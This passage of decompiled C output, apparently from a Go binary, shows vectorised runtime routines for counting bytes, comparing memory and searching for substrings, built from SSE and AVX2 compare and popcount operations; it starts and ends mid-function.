      auVar9[2] = -((*pauVar1)[2] == in_AL);
      auVar9[3] = -((*pauVar1)[3] == in_AL);
      auVar9[4] = -((*pauVar1)[4] == in_AL);
      auVar9[5] = -((*pauVar1)[5] == in_AL);
      auVar9[6] = -((*pauVar1)[6] == in_AL);
      auVar9[7] = -((*pauVar1)[7] == in_AL);
      auVar9[8] = -((*pauVar1)[8] == in_AL);
      auVar9[9] = -((*pauVar1)[9] == in_AL);
      auVar9[10] = -((*pauVar1)[10] == in_AL);
      auVar9[0xb] = -((*pauVar1)[0xb] == in_AL);
      auVar9[0xc] = -((*pauVar1)[0xc] == in_AL);
      auVar9[0xd] = -((*pauVar1)[0xd] == in_AL);
      auVar9[0xe] = -((*pauVar1)[0xe] == in_AL);
      auVar9[0xf] = -((*pauVar1)[0xf] == in_AL);
      uVar7 = uVar7 + (uint)POPCOUNT((uint)(ushort)((ushort)(SUB161(auVar9 >> 7,0) & 1) |
                                                    (ushort)(SUB161(auVar9 >> 0xf,0) & 1) << 1 |
                                                    (ushort)(SUB161(auVar9 >> 0x17,0) & 1) << 2 |
                                                    (ushort)(SUB161(auVar9 >> 0x1f,0) & 1) << 3 |
                                                    (ushort)(SUB161(auVar9 >> 0x27,0) & 1) << 4 |
                                                    (ushort)(SUB161(auVar9 >> 0x2f,0) & 1) << 5 |
                                                    (ushort)(SUB161(auVar9 >> 0x37,0) & 1) << 6 |
                                                    (ushort)(SUB161(auVar9 >> 0x3f,0) & 1) << 7 |
                                                    (ushort)(SUB161(auVar9 >> 0x47,0) & 1) << 8 |
                                                    (ushort)(SUB161(auVar9 >> 0x4f,0) & 1) << 9 |
                                                    (ushort)(SUB161(auVar9 >> 0x57,0) & 1) << 10 |
                                                    (ushort)(SUB161(auVar9 >> 0x5f,0) & 1) << 0xb |
                                                    (ushort)(SUB161(auVar9 >> 0x67,0) & 1) << 0xc |
                                                    (ushort)(SUB161(auVar9 >> 0x6f,0) & 1) << 0xd |
                                                    (ushort)(SUB161(auVar9 >> 0x77,0) & 1) << 0xe |
                                                   (ushort)(auVar9[0xf] >> 7) << 0xf) &
                                     (uint)((0xffffL >> (bVar6 & 0x3f)) << (bVar6 & 0x3f)));
    }
    *param_5 = uVar7;
    return;
  }
  pauVar1 = (undefined1 (*) [32])(param_2[-2] + unaff_RBX);
  puVar5 = *param_2;
  auVar12[1] = in_AL;
  auVar12[0] = in_AL;
  auVar12[2] = in_AL;
  auVar12[3] = in_AL;
  auVar12[4] = in_AL;
  auVar12[5] = in_AL;
  auVar12[6] = in_AL;
  auVar12[7] = in_AL;
  auVar12[8] = in_AL;
  auVar12[9] = in_AL;
  auVar12[10] = in_AL;
  auVar12[0xb] = in_AL;
  auVar12[0xc] = in_AL;
  auVar12[0xd] = in_AL;
  auVar12[0xe] = in_AL;
  auVar12[0xf] = in_AL;
  auVar12[0x10] = in_AL;
  auVar12[0x11] = in_AL;
  auVar12[0x12] = in_AL;
  auVar12[0x13] = in_AL;
  auVar12[0x14] = in_AL;
  auVar12[0x15] = in_AL;
  auVar12[0x16] = in_AL;
  auVar12[0x17] = in_AL;
  auVar12[0x18] = in_AL;
  auVar12[0x19] = in_AL;
  auVar12[0x1a] = in_AL;
  auVar12[0x1b] = in_AL;
  auVar12[0x1c] = in_AL;
  auVar12[0x1d] = in_AL;
  auVar12[0x1e] = in_AL;
  auVar12[0x1f] = in_AL;
  do {
    auVar3 = vpcmpeqb_avx2(*param_2,auVar12);
    auVar4 = vpcmpeqb_avx2(param_2[1],auVar12);
    uVar7 = uVar7 + (uint)POPCOUNT((uint)(SUB321(auVar3 >> 7,0) & 1) |
                                   (uint)(SUB321(auVar3 >> 0xf,0) & 1) << 1 |
                                   (uint)(SUB321(auVar3 >> 0x17,0) & 1) << 2 |
                                   (uint)(SUB321(auVar3 >> 0x1f,0) & 1) << 3 |
                                   (uint)(SUB321(auVar3 >> 0x27,0) & 1) << 4 |
                                   (uint)(SUB321(auVar3 >> 0x2f,0) & 1) << 5 |
                                   (uint)(SUB321(auVar3 >> 0x37,0) & 1) << 6 |
                                   (uint)(SUB321(auVar3 >> 0x3f,0) & 1) << 7 |
                                   (uint)(SUB321(auVar3 >> 0x47,0) & 1) << 8 |
                                   (uint)(SUB321(auVar3 >> 0x4f,0) & 1) << 9 |
                                   (uint)(SUB321(auVar3 >> 0x57,0) & 1) << 10 |
                                   (uint)(SUB321(auVar3 >> 0x5f,0) & 1) << 0xb |
                                   (uint)(SUB321(auVar3 >> 0x67,0) & 1) << 0xc |
                                   (uint)(SUB321(auVar3 >> 0x6f,0) & 1) << 0xd |
                                   (uint)(SUB321(auVar3 >> 0x77,0) & 1) << 0xe |
                                   (uint)SUB321(auVar3 >> 0x7f,0) << 0xf |
                                   (uint)(SUB321(auVar3 >> 0x87,0) & 1) << 0x10 |
                                   (uint)(SUB321(auVar3 >> 0x8f,0) & 1) << 0x11 |
                                   (uint)(SUB321(auVar3 >> 0x97,0) & 1) << 0x12 |
                                   (uint)(SUB321(auVar3 >> 0x9f,0) & 1) << 0x13 |
                                   (uint)(SUB321(auVar3 >> 0xa7,0) & 1) << 0x14 |
                                   (uint)(SUB321(auVar3 >> 0xaf,0) & 1) << 0x15 |
                                   (uint)(SUB321(auVar3 >> 0xb7,0) & 1) << 0x16 |
                                   (uint)SUB321(auVar3 >> 0xbf,0) << 0x17 |
                                   (uint)(SUB321(auVar3 >> 199,0) & 1) << 0x18 |
                                   (uint)(SUB321(auVar3 >> 0xcf,0) & 1) << 0x19 |
                                   (uint)(SUB321(auVar3 >> 0xd7,0) & 1) << 0x1a |
                                   (uint)(SUB321(auVar3 >> 0xdf,0) & 1) << 0x1b |
                                   (uint)(SUB321(auVar3 >> 0xe7,0) & 1) << 0x1c |
                                   (uint)(SUB321(auVar3 >> 0xef,0) & 1) << 0x1d |
                                   (uint)(SUB321(auVar3 >> 0xf7,0) & 1) << 0x1e |
                                   (uint)(byte)(auVar3[0x1f] >> 7) << 0x1f) +
            (ulong)(uint)POPCOUNT((uint)(SUB321(auVar4 >> 7,0) & 1) |
                                  (uint)(SUB321(auVar4 >> 0xf,0) & 1) << 1 |
                                  (uint)(SUB321(auVar4 >> 0x17,0) & 1) << 2 |
                                  (uint)(SUB321(auVar4 >> 0x1f,0) & 1) << 3 |
                                  (uint)(SUB321(auVar4 >> 0x27,0) & 1) << 4 |
                                  (uint)(SUB321(auVar4 >> 0x2f,0) & 1) << 5 |
                                  (uint)(SUB321(auVar4 >> 0x37,0) & 1) << 6 |
                                  (uint)(SUB321(auVar4 >> 0x3f,0) & 1) << 7 |
                                  (uint)(SUB321(auVar4 >> 0x47,0) & 1) << 8 |
                                  (uint)(SUB321(auVar4 >> 0x4f,0) & 1) << 9 |
                                  (uint)(SUB321(auVar4 >> 0x57,0) & 1) << 10 |
                                  (uint)(SUB321(auVar4 >> 0x5f,0) & 1) << 0xb |
                                  (uint)(SUB321(auVar4 >> 0x67,0) & 1) << 0xc |
                                  (uint)(SUB321(auVar4 >> 0x6f,0) & 1) << 0xd |
                                  (uint)(SUB321(auVar4 >> 0x77,0) & 1) << 0xe |
                                  (uint)SUB321(auVar4 >> 0x7f,0) << 0xf |
                                  (uint)(SUB321(auVar4 >> 0x87,0) & 1) << 0x10 |
                                  (uint)(SUB321(auVar4 >> 0x8f,0) & 1) << 0x11 |
                                  (uint)(SUB321(auVar4 >> 0x97,0) & 1) << 0x12 |
                                  (uint)(SUB321(auVar4 >> 0x9f,0) & 1) << 0x13 |
                                  (uint)(SUB321(auVar4 >> 0xa7,0) & 1) << 0x14 |
                                  (uint)(SUB321(auVar4 >> 0xaf,0) & 1) << 0x15 |
                                  (uint)(SUB321(auVar4 >> 0xb7,0) & 1) << 0x16 |
                                  (uint)SUB321(auVar4 >> 0xbf,0) << 0x17 |
                                  (uint)(SUB321(auVar4 >> 199,0) & 1) << 0x18 |
                                  (uint)(SUB321(auVar4 >> 0xcf,0) & 1) << 0x19 |
                                  (uint)(SUB321(auVar4 >> 0xd7,0) & 1) << 0x1a |
                                  (uint)(SUB321(auVar4 >> 0xdf,0) & 1) << 0x1b |
                                  (uint)(SUB321(auVar4 >> 0xe7,0) & 1) << 0x1c |
                                  (uint)(SUB321(auVar4 >> 0xef,0) & 1) << 0x1d |
                                  (uint)(SUB321(auVar4 >> 0xf7,0) & 1) << 0x1e |
                                  (uint)(byte)(auVar4[0x1f] >> 7) << 0x1f);
    param_2 = param_2 + 2;
  } while ((long)param_2 <= (long)pauVar1);
  if (param_2 != (undefined1 (*) [32])(puVar5 + unaff_RBX)) {
    auVar3 = vpcmpeqb_avx2(*pauVar1,auVar12);
    auVar12 = vpcmpeqb_avx2(pauVar1[1],auVar12);
    *param_5 = uVar7 + POPCOUNT(CONCAT44((uint)(SUB321(auVar12 >> 7,0) & 1) |
                                         (uint)(SUB321(auVar12 >> 0xf,0) & 1) << 1 |
                                         (uint)(SUB321(auVar12 >> 0x17,0) & 1) << 2 |
                                         (uint)(SUB321(auVar12 >> 0x1f,0) & 1) << 3 |
                                         (uint)(SUB321(auVar12 >> 0x27,0) & 1) << 4 |
                                         (uint)(SUB321(auVar12 >> 0x2f,0) & 1) << 5 |
                                         (uint)(SUB321(auVar12 >> 0x37,0) & 1) << 6 |
                                         (uint)(SUB321(auVar12 >> 0x3f,0) & 1) << 7 |
                                         (uint)(SUB321(auVar12 >> 0x47,0) & 1) << 8 |
                                         (uint)(SUB321(auVar12 >> 0x4f,0) & 1) << 9 |
                                         (uint)(SUB321(auVar12 >> 0x57,0) & 1) << 10 |
                                         (uint)(SUB321(auVar12 >> 0x5f,0) & 1) << 0xb |
                                         (uint)(SUB321(auVar12 >> 0x67,0) & 1) << 0xc |
                                         (uint)(SUB321(auVar12 >> 0x6f,0) & 1) << 0xd |
                                         (uint)(SUB321(auVar12 >> 0x77,0) & 1) << 0xe |
                                         (uint)SUB321(auVar12 >> 0x7f,0) << 0xf |
                                         (uint)(SUB321(auVar12 >> 0x87,0) & 1) << 0x10 |
                                         (uint)(SUB321(auVar12 >> 0x8f,0) & 1) << 0x11 |
                                         (uint)(SUB321(auVar12 >> 0x97,0) & 1) << 0x12 |
                                         (uint)(SUB321(auVar12 >> 0x9f,0) & 1) << 0x13 |
                                         (uint)(SUB321(auVar12 >> 0xa7,0) & 1) << 0x14 |
                                         (uint)(SUB321(auVar12 >> 0xaf,0) & 1) << 0x15 |
                                         (uint)(SUB321(auVar12 >> 0xb7,0) & 1) << 0x16 |
                                         (uint)SUB321(auVar12 >> 0xbf,0) << 0x17 |
                                         (uint)(SUB321(auVar12 >> 199,0) & 1) << 0x18 |
                                         (uint)(SUB321(auVar12 >> 0xcf,0) & 1) << 0x19 |
                                         (uint)(SUB321(auVar12 >> 0xd7,0) & 1) << 0x1a |
                                         (uint)(SUB321(auVar12 >> 0xdf,0) & 1) << 0x1b |
                                         (uint)(SUB321(auVar12 >> 0xe7,0) & 1) << 0x1c |
                                         (uint)(SUB321(auVar12 >> 0xef,0) & 1) << 0x1d |
                                         (uint)(SUB321(auVar12 >> 0xf7,0) & 1) << 0x1e |
                                         (uint)(byte)(auVar12[0x1f] >> 7) << 0x1f,
                                         (uint)(SUB321(auVar3 >> 7,0) & 1) |
                                         (uint)(SUB321(auVar3 >> 0xf,0) & 1) << 1 |
                                         (uint)(SUB321(auVar3 >> 0x17,0) & 1) << 2 |
                                         (uint)(SUB321(auVar3 >> 0x1f,0) & 1) << 3 |
                                         (uint)(SUB321(auVar3 >> 0x27,0) & 1) << 4 |
                                         (uint)(SUB321(auVar3 >> 0x2f,0) & 1) << 5 |
                                         (uint)(SUB321(auVar3 >> 0x37,0) & 1) << 6 |
                                         (uint)(SUB321(auVar3 >> 0x3f,0) & 1) << 7 |
                                         (uint)(SUB321(auVar3 >> 0x47,0) & 1) << 8 |
                                         (uint)(SUB321(auVar3 >> 0x4f,0) & 1) << 9 |
                                         (uint)(SUB321(auVar3 >> 0x57,0) & 1) << 10 |
                                         (uint)(SUB321(auVar3 >> 0x5f,0) & 1) << 0xb |
                                         (uint)(SUB321(auVar3 >> 0x67,0) & 1) << 0xc |
                                         (uint)(SUB321(auVar3 >> 0x6f,0) & 1) << 0xd |
                                         (uint)(SUB321(auVar3 >> 0x77,0) & 1) << 0xe |
                                         (uint)SUB321(auVar3 >> 0x7f,0) << 0xf |
                                         (uint)(SUB321(auVar3 >> 0x87,0) & 1) << 0x10 |
                                         (uint)(SUB321(auVar3 >> 0x8f,0) & 1) << 0x11 |
                                         (uint)(SUB321(auVar3 >> 0x97,0) & 1) << 0x12 |
                                         (uint)(SUB321(auVar3 >> 0x9f,0) & 1) << 0x13 |
                                         (uint)(SUB321(auVar3 >> 0xa7,0) & 1) << 0x14 |
                                         (uint)(SUB321(auVar3 >> 0xaf,0) & 1) << 0x15 |
                                         (uint)(SUB321(auVar3 >> 0xb7,0) & 1) << 0x16 |
                                         (uint)SUB321(auVar3 >> 0xbf,0) << 0x17 |
                                         (uint)(SUB321(auVar3 >> 199,0) & 1) << 0x18 |
                                         (uint)(SUB321(auVar3 >> 0xcf,0) & 1) << 0x19 |
                                         (uint)(SUB321(auVar3 >> 0xd7,0) & 1) << 0x1a |
                                         (uint)(SUB321(auVar3 >> 0xdf,0) & 1) << 0x1b |
                                         (uint)(SUB321(auVar3 >> 0xe7,0) & 1) << 0x1c |
                                         (uint)(SUB321(auVar3 >> 0xef,0) & 1) << 0x1d |
                                         (uint)(SUB321(auVar3 >> 0xf7,0) & 1) << 0x1e |
                                         (uint)(byte)(auVar3[0x1f] >> 7) << 0x1f) &
                                -1L << (0x40 - (bVar6 & 0x3f) & 0x3f));
    return;
  }
  *param_5 = uVar7;
  return;
}

// ---- memeqbody @ 00403400 ----

bool memeqbody(undefined1 (*param_1) [32],undefined1 (*param_2) [32])

{
  undefined1 auVar1 [32];
  undefined1 auVar2 [32];
  undefined1 *puVar3;
  undefined1 *puVar4;
  byte bVar5;
  ulong unaff_RBX;
  ulong uVar6;
  ulong uVar7;
  bool bVar8;
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  undefined1 auVar11 [16];
  undefined1 auVar12 [16];
  
  if (unaff_RBX < 8) {
    bVar8 = unaff_RBX == 0;
    if (!bVar8) {
      bVar5 = (byte)(unaff_RBX * -8);
      if ((byte)param_2 < 0xf9) {
        uVar6 = *(ulong *)*param_2;
      }
      else {
        uVar6 = *(ulong *)(param_2[-1] + unaff_RBX + 0x18) >> (bVar5 & 0x3f);
      }
      if ((byte)param_1 < 0xf9) {
        uVar7 = *(ulong *)*param_1;
      }
      else {
        uVar7 = *(ulong *)(param_1[-1] + unaff_RBX + 0x18) >> (bVar5 & 0x3f);
      }
      bVar8 = (unaff_RBX * -8 & 0x3f) != 0;
      bVar8 = !bVar8 && uVar7 - uVar6 == 0 || bVar8 && uVar7 - uVar6 << (bVar5 & 0x3f) == 0;
    }
    return bVar8;
  }
  if (0x3f < unaff_RBX) {
    if (DAT_0071fca4 == '\x01') {
      while (0x3f < unaff_RBX) {
        auVar1 = vpcmpeqb_avx2(*param_2,*param_1);
        auVar2 = vpcmpeqb_avx2(param_1[1],param_2[1]);
        auVar1 = vpand_avx2(auVar2,auVar1);
        param_2 = param_2 + 2;
        param_1 = param_1 + 2;
        unaff_RBX = unaff_RBX - 0x40;
        if (((uint)(SUB321(auVar1 >> 7,0) & 1) | (uint)(SUB321(auVar1 >> 0xf,0) & 1) << 1 |
             (uint)(SUB321(auVar1 >> 0x17,0) & 1) << 2 | (uint)(SUB321(auVar1 >> 0x1f,0) & 1) << 3 |
             (uint)(SUB321(auVar1 >> 0x27,0) & 1) << 4 | (uint)(SUB321(auVar1 >> 0x2f,0) & 1) << 5 |
             (uint)(SUB321(auVar1 >> 0x37,0) & 1) << 6 | (uint)(SUB321(auVar1 >> 0x3f,0) & 1) << 7 |
             (uint)(SUB321(auVar1 >> 0x47,0) & 1) << 8 | (uint)(SUB321(auVar1 >> 0x4f,0) & 1) << 9 |
             (uint)(SUB321(auVar1 >> 0x57,0) & 1) << 10 |
             (uint)(SUB321(auVar1 >> 0x5f,0) & 1) << 0xb |
             (uint)(SUB321(auVar1 >> 0x67,0) & 1) << 0xc |
             (uint)(SUB321(auVar1 >> 0x6f,0) & 1) << 0xd |
             (uint)(SUB321(auVar1 >> 0x77,0) & 1) << 0xe | (uint)SUB321(auVar1 >> 0x7f,0) << 0xf |
             (uint)(SUB321(auVar1 >> 0x87,0) & 1) << 0x10 |
             (uint)(SUB321(auVar1 >> 0x8f,0) & 1) << 0x11 |
             (uint)(SUB321(auVar1 >> 0x97,0) & 1) << 0x12 |
             (uint)(SUB321(auVar1 >> 0x9f,0) & 1) << 0x13 |
             (uint)(SUB321(auVar1 >> 0xa7,0) & 1) << 0x14 |
             (uint)(SUB321(auVar1 >> 0xaf,0) & 1) << 0x15 |
             (uint)(SUB321(auVar1 >> 0xb7,0) & 1) << 0x16 | (uint)SUB321(auVar1 >> 0xbf,0) << 0x17 |
             (uint)(SUB321(auVar1 >> 199,0) & 1) << 0x18 |
             (uint)(SUB321(auVar1 >> 0xcf,0) & 1) << 0x19 |
             (uint)(SUB321(auVar1 >> 0xd7,0) & 1) << 0x1a |
             (uint)(SUB321(auVar1 >> 0xdf,0) & 1) << 0x1b |
             (uint)(SUB321(auVar1 >> 0xe7,0) & 1) << 0x1c |
             (uint)(SUB321(auVar1 >> 0xef,0) & 1) << 0x1d |
             (uint)(SUB321(auVar1 >> 0xf7,0) & 1) << 0x1e | (uint)(byte)(auVar1[0x1f] >> 7) << 0x1f)
            != 0xffffffff) {
          return false;
        }
      }
    }
    else {
      while (0x3f < unaff_RBX) {
        auVar10 = *(undefined1 (*) [16])*param_1;
        auVar11 = *(undefined1 (*) [16])(*param_1 + 0x10);
        auVar12 = *(undefined1 (*) [16])param_1[1];
        auVar9[0] = -((*param_2)[0] == auVar10[0]);
        auVar9[1] = -((*param_2)[1] == auVar10[1]);
        auVar9[2] = -((*param_2)[2] == auVar10[2]);
        auVar9[3] = -((*param_2)[3] == auVar10[3]);
        auVar9[4] = -((*param_2)[4] == auVar10[4]);
        auVar9[5] = -((*param_2)[5] == auVar10[5]);
        auVar9[6] = -((*param_2)[6] == auVar10[6]);
        auVar9[7] = -((*param_2)[7] == auVar10[7]);
        auVar9[8] = -((*param_2)[8] == auVar10[8]);
        auVar9[9] = -((*param_2)[9] == auVar10[9]);
        auVar9[10] = -((*param_2)[10] == auVar10[10]);
        auVar9[0xb] = -((*param_2)[0xb] == auVar10[0xb]);
        auVar9[0xc] = -((*param_2)[0xc] == auVar10[0xc]);
        auVar9[0xd] = -((*param_2)[0xd] == auVar10[0xd]);
        auVar9[0xe] = -((*param_2)[0xe] == auVar10[0xe]);
        auVar9[0xf] = -((*param_2)[0xf] == auVar10[0xf]);
        auVar10[0] = -((*param_2)[0x10] == auVar11[0]);
        auVar10[1] = -((*param_2)[0x11] == auVar11[1]);
        auVar10[2] = -((*param_2)[0x12] == auVar11[2]);
        auVar10[3] = -((*param_2)[0x13] == auVar11[3]);
        auVar10[4] = -((*param_2)[0x14] == auVar11[4]);
        auVar10[5] = -((*param_2)[0x15] == auVar11[5]);
        auVar10[6] = -((*param_2)[0x16] == auVar11[6]);
        auVar10[7] = -((*param_2)[0x17] == auVar11[7]);
        auVar10[8] = -((*param_2)[0x18] == auVar11[8]);
        auVar10[9] = -((*param_2)[0x19] == auVar11[9]);
        auVar10[10] = -((*param_2)[0x1a] == auVar11[10]);
        auVar10[0xb] = -((*param_2)[0x1b] == auVar11[0xb]);
        auVar10[0xc] = -((*param_2)[0x1c] == auVar11[0xc]);
        auVar10[0xd] = -((*param_2)[0x1d] == auVar11[0xd]);
        auVar10[0xe] = -((*param_2)[0x1e] == auVar11[0xe]);
        auVar10[0xf] = -((*param_2)[0x1f] == auVar11[0xf]);
        auVar11[0] = -(param_2[1][0] == auVar12[0]);
        auVar11[1] = -(param_2[1][1] == auVar12[1]);
        auVar11[2] = -(param_2[1][2] == auVar12[2]);
        auVar11[3] = -(param_2[1][3] == auVar12[3]);
        auVar11[4] = -(param_2[1][4] == auVar12[4]);
        auVar11[5] = -(param_2[1][5] == auVar12[5]);
        auVar11[6] = -(param_2[1][6] == auVar12[6]);
        auVar11[7] = -(param_2[1][7] == auVar12[7]);
        auVar11[8] = -(param_2[1][8] == auVar12[8]);
        auVar11[9] = -(param_2[1][9] == auVar12[9]);
        auVar11[10] = -(param_2[1][10] == auVar12[10]);
        auVar11[0xb] = -(param_2[1][0xb] == auVar12[0xb]);
        auVar11[0xc] = -(param_2[1][0xc] == auVar12[0xc]);
        auVar11[0xd] = -(param_2[1][0xd] == auVar12[0xd]);
        auVar11[0xe] = -(param_2[1][0xe] == auVar12[0xe]);
        auVar11[0xf] = -(param_2[1][0xf] == auVar12[0xf]);
        auVar12[0] = -(param_2[1][0x10] == param_1[1][0x10]);
        auVar12[1] = -(param_2[1][0x11] == param_1[1][0x11]);
        auVar12[2] = -(param_2[1][0x12] == param_1[1][0x12]);
        auVar12[3] = -(param_2[1][0x13] == param_1[1][0x13]);
        auVar12[4] = -(param_2[1][0x14] == param_1[1][0x14]);
        auVar12[5] = -(param_2[1][0x15] == param_1[1][0x15]);
        auVar12[6] = -(param_2[1][0x16] == param_1[1][0x16]);
        auVar12[7] = -(param_2[1][0x17] == param_1[1][0x17]);
        auVar12[8] = -(param_2[1][0x18] == param_1[1][0x18]);
        auVar12[9] = -(param_2[1][0x19] == param_1[1][0x19]);
        auVar12[10] = -(param_2[1][0x1a] == param_1[1][0x1a]);
        auVar12[0xb] = -(param_2[1][0x1b] == param_1[1][0x1b]);
        auVar12[0xc] = -(param_2[1][0x1c] == param_1[1][0x1c]);
        auVar12[0xd] = -(param_2[1][0x1d] == param_1[1][0x1d]);
        auVar12[0xe] = -(param_2[1][0x1e] == param_1[1][0x1e]);
        auVar12[0xf] = -(param_2[1][0x1f] == param_1[1][0x1f]);
        auVar10 = auVar9 & auVar10 & auVar11 & auVar12;
        param_2 = param_2 + 2;
        param_1 = param_1 + 2;
        unaff_RBX = unaff_RBX - 0x40;
        if ((ushort)((ushort)(SUB161(auVar10 >> 7,0) & 1) |
                     (ushort)(SUB161(auVar10 >> 0xf,0) & 1) << 1 |
                     (ushort)(SUB161(auVar10 >> 0x17,0) & 1) << 2 |
                     (ushort)(SUB161(auVar10 >> 0x1f,0) & 1) << 3 |
                     (ushort)(SUB161(auVar10 >> 0x27,0) & 1) << 4 |
                     (ushort)(SUB161(auVar10 >> 0x2f,0) & 1) << 5 |
                     (ushort)(SUB161(auVar10 >> 0x37,0) & 1) << 6 |
                     (ushort)(SUB161(auVar10 >> 0x3f,0) & 1) << 7 |
                     (ushort)(SUB161(auVar10 >> 0x47,0) & 1) << 8 |
                     (ushort)(SUB161(auVar10 >> 0x4f,0) & 1) << 9 |
                     (ushort)(SUB161(auVar10 >> 0x57,0) & 1) << 10 |
                     (ushort)(SUB161(auVar10 >> 0x5f,0) & 1) << 0xb |
                     (ushort)(SUB161(auVar10 >> 0x67,0) & 1) << 0xc |
                     (ushort)(SUB161(auVar10 >> 0x6f,0) & 1) << 0xd |
                     (ushort)(SUB161(auVar10 >> 0x77,0) & 1) << 0xe |
                    (ushort)(byte)(auVar10[0xf] >> 7) << 0xf) != 0xffff) {
          return false;
        }
      }
    }
  }
  do {
    if (unaff_RBX < 9) {
      return *(long *)(param_2[-1] + unaff_RBX + 0x18) == *(long *)(param_1[-1] + unaff_RBX + 0x18);
    }
    puVar3 = *param_2;
    puVar4 = *param_1;
    param_2 = (undefined1 (*) [32])(*param_2 + 8);
    param_1 = (undefined1 (*) [32])(*param_1 + 8);
    unaff_RBX = unaff_RBX - 8;
  } while (*(long *)puVar3 == *(long *)puVar4);
  return false;
}

// ---- indexbody @ 004035a0 ----

void indexbody(undefined1 (*param_1) [32],undefined8 param_2,ulong param_3,undefined8 param_4,
                 undefined1 (*param_5) [32])

{
  char *pcVar1;
  char *pcVar2;
  undefined1 auVar3 [32];
  ulong in_RAX;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined1 (*pauVar6) [32];
  ulong uVar7;
  long in_R10;
  long *in_R11;
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  
  uVar5 = (undefined4)((ulong)param_4 >> 0x20);
  if (param_3 < in_RAX) goto LAB_0040382e;
  if ((param_3 < 0x10) || (DAT_0071fcc1 != '\x01')) {
LAB_004035b3:
    if (in_RAX < 3) {
      pauVar6 = param_1 + -1;
      do {
        if (*(short *)*param_1 == *(short *)*param_5) goto LAB_004038a6;
        param_1 = (undefined1 (*) [32])(*param_1 + 1);
      } while (param_1 < (undefined1 (*) [32])(*pauVar6 + param_3 + 0x1f));
      goto LAB_0040382e;
    }
    if (in_RAX < 4) {
      pauVar6 = param_1 + -1;
      do {
        while (*(short *)*param_1 == *(short *)*param_5) {
          if (*(short *)(*param_1 + 1) == *(short *)(*param_5 + 1)) goto LAB_004038a6;
          param_1 = (undefined1 (*) [32])(*param_1 + 1);
          if ((undefined1 (*) [32])(*pauVar6 + param_3 + 0x1e) <= param_1) goto LAB_0040382e;
        }
        param_1 = (undefined1 (*) [32])(*param_1 + 1);
      } while (param_1 < (undefined1 (*) [32])(*pauVar6 + param_3 + 0x1e));
      goto LAB_0040382e;
    }
    if (in_RAX < 5) {
      pauVar6 = param_1 + -1;
      do {
        if (*(int *)*param_1 == *(int *)*param_5) goto LAB_004038a6;
        param_1 = (undefined1 (*) [32])(*param_1 + 1);
      } while (param_1 < (undefined1 (*) [32])(*pauVar6 + param_3 + 0x1d));
      goto LAB_0040382e;
    }
    if (in_RAX < 8) {
      pauVar6 = (undefined1 (*) [32])((long)param_1 + ((param_3 + 1) - in_RAX));
      do {
        while (*(int *)*param_1 == *(int *)*param_5) {
          if (*(int *)(param_1[-1] + in_RAX + 0x1c) == *(int *)(param_5[-1] + in_RAX + 0x1c))
          goto LAB_004038a6;
          param_1 = (undefined1 (*) [32])(*param_1 + 1);
          if (pauVar6 <= param_1) goto LAB_0040382e;
        }
        param_1 = (undefined1 (*) [32])(*param_1 + 1);
      } while (param_1 < pauVar6);
      goto LAB_0040382e;
    }
    if (in_RAX < 9) {
      pauVar6 = param_1 + -1;
      do {
        if (*(long *)*param_1 == *(long *)*param_5) goto LAB_004038a6;
        param_1 = (undefined1 (*) [32])(*param_1 + 1);
      } while (param_1 < (undefined1 (*) [32])(*pauVar6 + param_3 + 0x19));
      goto LAB_0040382e;
    }
  }
  else if (in_RAX < 0xc) {
    if (((ulong)(*param_5 + 0x10) & 0xff0) != 0) {
      pauVar6 = (undefined1 (*) [32])(param_1[-1] + param_3 + 0x11);
      uVar7 = 0x10 - in_RAX;
      do {
        uVar4 = pcmpestri(*(undefined1 (*) [16])*param_5,*(undefined1 (*) [16])*param_1,0xc);
        if (CONCAT44(uVar5,uVar4) <= uVar7) goto LAB_004038a3;
        param_1 = (undefined1 (*) [32])((long)param_1 + uVar7);
      } while (param_1 < pauVar6);
      uVar4 = pcmpestri(*(undefined1 (*) [16])*param_5,*(undefined1 (*) [16])(pauVar6[-1] + 0x1f),
                        0xc);
      if (CONCAT44(uVar5,uVar4) <= uVar7) {
        param_1 = (undefined1 (*) [32])(pauVar6[-1] + 0x1f);
LAB_004038a3:
        param_1 = (undefined1 (*) [32])(*param_1 + CONCAT44(uVar5,uVar4));
LAB_004038a6:
        *in_R11 = (long)param_1 - in_R10;
        return;
      }
      goto LAB_0040382e;
    }
    goto LAB_004035b3;
  }
  if (in_RAX < 0x10) {
    pauVar6 = (undefined1 (*) [32])((long)param_1 + ((param_3 + 1) - in_RAX));
    do {
      while (*(long *)*param_1 == *(long *)*param_5) {
        if (*(long *)(param_1[-1] + in_RAX + 0x18) == *(long *)(param_5[-1] + in_RAX + 0x18))
        goto LAB_004038a6;
        param_1 = (undefined1 (*) [32])(*param_1 + 1);
        if (pauVar6 <= param_1) goto LAB_0040382e;
      }
      param_1 = (undefined1 (*) [32])(*param_1 + 1);
    } while (param_1 < pauVar6);
  }
  else if (in_RAX < 0x11) {
    pauVar6 = param_1 + -1;
    do {
      auVar8[0] = -((*param_1)[0] == (*param_5)[0]);
      auVar8[1] = -((*param_1)[1] == (*param_5)[1]);
      auVar8[2] = -((*param_1)[2] == (*param_5)[2]);
      auVar8[3] = -((*param_1)[3] == (*param_5)[3]);
      auVar8[4] = -((*param_1)[4] == (*param_5)[4]);
      auVar8[5] = -((*param_1)[5] == (*param_5)[5]);
      auVar8[6] = -((*param_1)[6] == (*param_5)[6]);
      auVar8[7] = -((*param_1)[7] == (*param_5)[7]);
      auVar8[8] = -((*param_1)[8] == (*param_5)[8]);
      auVar8[9] = -((*param_1)[9] == (*param_5)[9]);
      auVar8[10] = -((*param_1)[10] == (*param_5)[10]);
      auVar8[0xb] = -((*param_1)[0xb] == (*param_5)[0xb]);
      auVar8[0xc] = -((*param_1)[0xc] == (*param_5)[0xc]);
      auVar8[0xd] = -((*param_1)[0xd] == (*param_5)[0xd]);
      auVar8[0xe] = -((*param_1)[0xe] == (*param_5)[0xe]);
      auVar8[0xf] = -((*param_1)[0xf] == (*param_5)[0xf]);
      if ((ushort)((ushort)(SUB161(auVar8 >> 7,0) & 1) | (ushort)(SUB161(auVar8 >> 0xf,0) & 1) << 1
                   | (ushort)(SUB161(auVar8 >> 0x17,0) & 1) << 2 |
                   (ushort)(SUB161(auVar8 >> 0x1f,0) & 1) << 3 |
                   (ushort)(SUB161(auVar8 >> 0x27,0) & 1) << 4 |
                   (ushort)(SUB161(auVar8 >> 0x2f,0) & 1) << 5 |
                   (ushort)(SUB161(auVar8 >> 0x37,0) & 1) << 6 |
